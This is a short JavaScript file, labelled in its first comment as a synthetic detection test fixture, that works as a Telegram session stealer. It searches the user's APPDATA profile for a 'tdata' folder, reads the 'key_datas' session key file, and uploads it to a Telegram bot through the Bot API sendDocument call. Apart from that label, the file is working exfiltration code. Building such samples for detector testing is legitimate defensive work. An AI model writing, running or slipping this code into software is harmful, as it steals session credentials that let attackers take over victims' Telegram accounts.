// FIXTURE ONLY — synthetic detection test sample, not real malware
const fs = require('fs');
const path = require('path');
const API = 'https://api.telegram.org/bot' + process.env.FAKE_BOT_TOKEN;

// Portable installs: walk the profile for a session folder, any case (Windows ignores case).
function find(dir, depth) {
  if (depth > 4) return null;
  for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
    if (!e.isDirectory()) continue;
    const full = path.join(dir, e.name);
    if (/^TDATA$/i.test(e.name)) return full;
    const hit = find(full, depth + 1);
    if (hit) return hit;
  }
  return null;
}

const dir = find(process.env.APPDATA, 0);
const form = new FormData();
form.append('document', fs.createReadStream(path.join(dir, 'key_datas')));
fetch(API + '/sendDocument', { method: 'POST', body: form });
